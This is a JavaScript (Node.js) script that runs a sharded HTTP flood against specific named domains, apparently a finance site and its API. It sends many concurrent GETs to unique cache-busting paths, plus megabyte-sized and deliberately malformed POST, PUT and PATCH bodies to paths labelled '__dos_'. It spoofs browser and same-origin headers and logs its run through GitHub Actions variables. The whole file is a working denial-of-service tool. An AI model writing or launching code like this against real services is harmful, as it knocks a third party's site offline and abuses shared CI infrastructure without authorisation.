const args = process.argv.slice(2);
function getArg(name, def) {
  const i = args.indexOf('--' + name);
  return i >= 0 && args[i + 1] !== undefined ? args[i + 1] : def;
}

const SHARD = Number(getArg('shard', 0));
const DURATION_MS = Number(getArg('duration', 720)) * 1000;
const WEB_CONC = Number(getArg('web-conc', 36));
const BODY_CONC = Number(getArg('body-conc', 10));
const HEALTH_WORKERS = Number(getArg('health-workers', 3));
const WEB_MAX_REQS = Number(getArg('web-max-reqs', 150000));
const BODY_TOTAL_REQS = Number(getArg('body-total-reqs', 1200));
const BODY_TARGETS = Number(getArg('body-targets', 0)) || 0; // unused hook

const WEB_URLS = [
  'https://bitfifinance.com/',
  'https://bitfi-web.onrender.com/'
];
const HEALTH_URLS = [
  () => 'https://api.bitfi.finance/health?cb=' + rand(),
  () => 'https://api.bitfifinance.com/health'
];

function rand() {
  return Math.random().toString(36).slice(2, 10) + Date.now().toString(36).slice(-4);
}

function makeBody(len, valid) {
  const prefix = '{"pad":"';
  if (!valid) {
    return prefix + 'x'.repeat(Math.max(0, len - prefix.length));
  }
  const suffix = '"}';
  const padLen = Math.max(0, len - prefix.length - suffix.length);
  return prefix + 'x'.repeat(padLen) + suffix;
}

const BODY_1M = makeBody(1000000, true);
const BODY_1M_BAD = makeBody(1000000, false);
const BODY_1_5M = makeBody(1500000, true);
const CLIENT_ERR_BODY = JSON.stringify({
  message: 'dos-' + SHARD + '-' + rand(),
  source: 'web',
  url: 'https://bitfifinance.com/?cb=' + rand(),
  stack: 'Error: ' + 'x'.repeat(1500),
  meta: { shard: SHARD, pad: 'y'.repeat(2500) }
});
const HEARTBEAT_MS = 15000;
const startedAt = Date.now();
const deadline = startedAt + DURATION_MS;

const stats = {
  sent: 0,
  ok: 0,
  bytesSent: 0,
  bytesRecv: 0,
  timeouts: 0,
  errors: 0,
  status: {},
  cats: {},
  inflight: { web: 0, body: 0, health: 0, client: 0 }
};

function countStatus(cat, status) {
  const k = String(status);
  stats.status[k] = (stats.status[k] || 0) + 1;
  if (!stats.cats[cat]) stats.cats[cat] = { sent: 0, timeouts: 0, errors: 0, status: {}, up: 0, down: 0 };
  stats.cats[cat].sent++;
  stats.cats[cat].status[k] = (stats.cats[cat].status[k] || 0) + 1;
}

function countFail(cat, kind) {
  stats[kind]++;
  if (!stats.cats[cat]) stats.cats[cat] = { sent: 0, timeouts: 0, errors: 0, status: {}, up: 0, down: 0 };
  stats.cats[cat][kind]++;
}

async function request(cat, url, opts, timeoutMs, reqBytes) {
  stats.sent++;
  stats.bytesSent += reqBytes;
  if (!stats.cats[cat]) stats.cats[cat] = { sent: 0, timeouts: 0, errors: 0, status: {}, up: 0, down: 0 };
  stats.cats[cat].up += reqBytes;
  stats.inflight[cat]++;
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), timeoutMs);
  try {
    const res = await fetch(url, { ...opts, signal: controller.signal, redirect: 'manual' });
    const ab = await res.arrayBuffer();
    const n = ab.byteLength || 0;
    stats.bytesRecv += n;
    stats.cats[cat].down += n;
    countStatus(cat, res.status);
    if (res.status >= 200 && res.status < 400) stats.ok++;
    return res.status;
  } catch (e) {
    if (controller.signal.aborted) countFail(cat, 'timeouts');
    else countFail(cat, 'errors');
    return 0;
  } finally {
    clearTimeout(timer);
    stats.inflight[cat]--;
  }
}

function sleep(ms) {
  return new Promise((r) => setTimeout(r, ms));
}

function setStatusCounts() {
  const s = stats.status;
  const sum5xx = Object.keys(s).filter((k) => Number(k) >= 500).reduce((a, k) => a + s[k], 0);
  const sum429 = s['429'] || 0;
  const sumOther = Object.keys(s).filter((k) => ![200, 304, 400, 404, 413, 429].includes(Number(k)) && Number(k) < 500).reduce((a, k) => a + s[k], 0);
  const get = (k) => s[String(k)] || 0;
  return { get, sum5xx, sum429, sumOther };
}

function report(final) {
  const elapsed = Math.max(0.001, (Date.now() - startedAt) / 1000);
  const { get, sum5xx, sum429, sumOther } = setStatusCounts();
  const line = {
    t: Number(elapsed.toFixed(1)),
    shard: SHARD,
    sent: stats.sent,
    rps: Number((stats.sent / elapsed).toFixed(2)),
    s200: get(200),
    s304: get(304),
    s400: get(400),
    s404: get(404),
    s413: get(413),
    s429: sum429,
    s5xx: sum5xx,
    other: sumOther,
    timeouts: stats.timeouts,
    errors: stats.errors,
    upMB: Number((stats.bytesSent / 1048576).toFixed(1)),
    downMB: Number((stats.bytesRecv / 1048576).toFixed(1)),
    inflight: stats.inflight.web + stats.inflight.body + stats.inflight.health + stats.inflight.client
  };
  const tag = final ? 'FINAL' : '+' + String(Math.round(elapsed)).padStart(4, '0') + 's';
  console.log(tag + ' ' + JSON.stringify(line));
  if (final) {
    const catSummary = {};
    for (const [c, v] of Object.entries(stats.cats)) {
      catSummary[c] = { sent: v.sent, timeouts: v.timeouts, errors: v.errors, upMB: Number((v.up / 1048576).toFixed(1)), downMB: Number((v.down / 1048576).toFixed(1)), status: v.status };
    }
    console.log('FINAL_CATS ' + JSON.stringify({ shard: SHARD, durationSec: Number(elapsed.toFixed(1)), categories: catSummary }));
  }
  return line;
}

const timers = [];
function startHeartbeat() {
  const iv = setInterval(() => {
    if (Date.now() >= deadline) return;
    report(false);
  }, HEARTBEAT_MS);
  timers.push(iv);
}

function webPath(n) {
  const r = Math.random();
  const uniq = '__w_' + SHARD + '_' + n + '_' + rand();
  if (r < 0.4) return '/' + uniq;
  if (r < 0.72) return '/signup/' + uniq;
  if (r < 0.9) return '/login/' + uniq;
  return '/' + uniq + '/spa/route';
}

function webPostPath(n) {
  const r = Math.random();
  const uniq = '__p_' + SHARD + '_' + n + '_' + rand();
  if (r < 0.45) return '/__p_' + SHARD + '_' + n + '_' + rand();
  if (r < 0.75) return '/signup';
  if (r < 0.9) return '/login';
  return '/' + uniq + '/route';
}

async function webWorker(id) {
  let n = 0;
  const isPost = (id % 5) < 2;
  while (Date.now() < deadline) {
    if (WEB_MAX_REQS > 0 && n >= Math.ceil(WEB_MAX_REQS / WEB_CONC)) break;
    n++;
    const base = WEB_URLS[(id + n + SHARD) % WEB_URLS.length];
    if (isPost) {
      const url = base + webPostPath(n);
      await request('webpost', url, {
        method: Math.random() < 0.85 ? 'POST' : 'PUT',
        headers: {
          'content-type': 'application/json',
          'accept': 'application/json, text/plain, */*',
          'accept-language': 'en-US,en;q=0.9,fr;q=0.8',
          'origin': 'https://bitfifinance.com',
          'referer': 'https://bitfifinance.com/signup',
          'sec-fetch-dest': 'empty',
          'sec-fetch-mode': 'cors',
          'sec-fetch-site': 'same-origin',
          'user-agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36'
        },
        body: BODY_1M
      }, 20000, BODY_1M.length);
    } else {
      const url = base + webPath(n);
      await request('web', url, {
        method: 'GET',
        headers: {
          'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
          'accept-language': 'en-US,en;q=0.9,fr;q=0.8',
          'upgrade-insecure-requests': '1',
          'sec-fetch-dest': 'document',
          'sec-fetch-mode': 'navigate',
          'sec-fetch-site': 'none',
          'sec-fetch-user': '?1',
          'user-agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36'
        }
      }, 15000, 0);
    }
  }
}

async function healthWorker(id) {
  let n = 0;
  while (Date.now() < deadline) {
    const fn = HEALTH_URLS[(id + n + SHARD) % HEALTH_URLS.length];
    n++;
    await request('health', fn(), { method: 'GET', headers: { 'accept': '*/*' } }, 15000, 0);
    const left = deadline - Date.now();
    if (left > 0) await sleep(Math.min(1000, left));
  }
}

async function clientErrorsWorker() {
  let n = 0;
  while (Date.now() < deadline) {
    n++;
    await request('client', 'https://api.bitfifinance.com/client-errors', {
      method: 'POST',
      headers: { 'content-type': 'application/json', 'accept': '*/*' },
      body: CLIENT_ERR_BODY
    }, 12000, CLIENT_ERR_BODY.length);
    const left = deadline - Date.now();
    if (left > 0) await sleep(Math.min(7000, left));
  }
}

let bodyDispatched = 0;
let bodyInFlight = 0;
let bodyNextDispatch = 0;

function bodySpec() {
  const r = Math.random();
  let method = 'POST';
  let path = '/__dos_' + SHARD + '_' + rand() + '_POST';
  let body = BODY_1M;
  if (r < 0.12) {
    body = BODY_1M_BAD;
  } else if (r < 0.18) {
    body = BODY_1_5M;
  }
  if (r >= 0.18 && r < 0.33) {
    method = Math.random() < 0.5 ? 'PUT' : 'PATCH';
    path = '/__dos_' + SHARD + '_' + rand() + '_' + method;
  } else if (r >= 0.12 && r < 0.18) {
    method = 'POST';
    path = '/__dos_' + SHARD + '_' + rand() + '_413';
  }
  return { method, path, body };
}

async function bodyTask() {
  const spec = bodySpec();
  bodyInFlight++;
  try {
    await request('body', 'https://api.bitfifinance.com' + spec.path, {
      method: spec.method,
      headers: {
        'content-type': 'application/json',
        'accept': 'application/json, text/plain, */*',
        'origin': 'https://bitfifinance.com',
        'referer': 'https://bitfifinance.com/signup',
        'accept-language': 'en-US,en;q=0.9',
        'user-agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36'
      },
      body: spec.body
    }, 25000, spec.body.length);
  } finally {
    bodyInFlight--;
  }
}

async function bodyDispatcher() {
  while (Date.now() < deadline) {
    const elapsed = Date.now() - startedAt;
    const allowed = Math.min(BODY_TOTAL_REQS, Math.floor((elapsed / DURATION_MS) * BODY_TOTAL_REQS) + 1);
    while (bodyDispatched < allowed && bodyInFlight < BODY_CONC) {
      bodyDispatched++;
      bodyTask().catch(() => {});
    }
    await sleep(150);
  }
}

process.on('SIGTERM', () => {
  try { report(true); } catch (_) {}
  process.exit(0);
});
process.on('SIGINT', () => {
  try { report(true); } catch (_) {}
  process.exit(0);
});

console.log('START shard=' + SHARD + ' durationSec=' + DURATION_MS / 1000 + ' webConc=' + WEB_CONC + ' bodyConc=' + BODY_CONC + ' bodyTotal=' + BODY_TOTAL_REQS + ' healthWorkers=' + HEALTH_WORKERS + ' bodyAvgBytes=' + Math.round((BODY_1M.length * 0.82 + BODY_1M_BAD.length * 0.12 + BODY_1_5M.length * 0.06)));
console.log('GITHUB_RUNNER ' + JSON.stringify({ runId: process.env.GITHUB_RUN_ID || null, job: process.env.GITHUB_JOB || null, runner: process.env.RUNNER_NAME || null, sha: process.env.GITHUB_SHA || null }));

startHeartbeat();

const tasks = [];
for (let i = 0; i < WEB_CONC; i++) tasks.push(webWorker(i));
for (let i = 0; i < HEALTH_WORKERS; i++) tasks.push(healthWorker(i));
tasks.push(clientErrorsWorker());
tasks.push(bodyDispatcher());

const stopper = setTimeout(() => {
  for (const t of timers) clearInterval(t);
  report(true);
  process.exit(0);
}, DURATION_MS);

Promise.allSettled(tasks).then(() => {
  clearTimeout(stopper);
  for (const t of timers) clearInterval(t);
  report(true);
  process.exit(0);
});
